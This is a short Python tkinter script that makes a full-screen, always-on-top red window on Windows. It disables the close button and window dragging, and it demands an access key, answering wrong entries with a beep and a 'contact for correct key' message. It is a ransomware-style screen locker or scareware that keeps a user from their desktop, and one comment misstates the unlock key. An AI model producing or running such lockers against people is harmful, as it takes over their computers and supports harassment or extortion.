import tkinter as tk
from tkinter import messagebox
import winsound
import os
import sys

root = tk.Tk()

#.Fill entire screen and make undraggable
root.geometry(f"{root.winfo_screenwidth()}x{root.winfo_screenheight()}")
root.overrideredirect(True)  # Remove title bar and borders
root.attributes("-topmost", True)  # Stay above other windows
root.config(background="red")

# Make window undraggable - bind all mouse events to do nothing
root.bind("<Button-1>", lambda e: "break")
root.bind("<B1-Motion>", lambda e: "break")
root.bind("<Button-3>", lambda e: "break")
root.bind("<B3-Motion>", lambda e: "break")
root.bind("<Enter>", lambda e: "break")
root.bind("<Leave>", lambda e: "break")
root.bind("<Key>", lambda e: "break")

def check_key():
    key = entry.get()
    if key == "messi39_610_2026_2014_ZERODAYEXPLOITE":
        # Close the app completely when correct key entered
        root.quit()
        root.destroy()
        sys.exit(0)
    else:
        winsound.Beep(1000, 2000)
        messagebox.showerror("Wrong Key", "Access denied - contact for correct key")

# Instruction label
tk.Label(root, text="Enter the access key to close", bg="red", fg="white").pack(pady=20)

# Entry field
entry = tk.Entry(root, width=50, bd=0, font=("Arial", 14))
entry.pack(pady=10)
entry.focus_set()

# Bind Enter key to check the input
root.bind("<Return>", lambda e: check_key())

# Submit button
btn = tk.Button(root, text="Submit Key", bg="white", fg="red", 
                command=check_key, font=("Arial", 12, "bold"))
btn.pack(pady=20)

# Make window close impossible via X button
root.protocol("WM_DELETE_WINDOW", lambda: None)

# Start main loop - app stays running until key 123 entered
root.mainloop()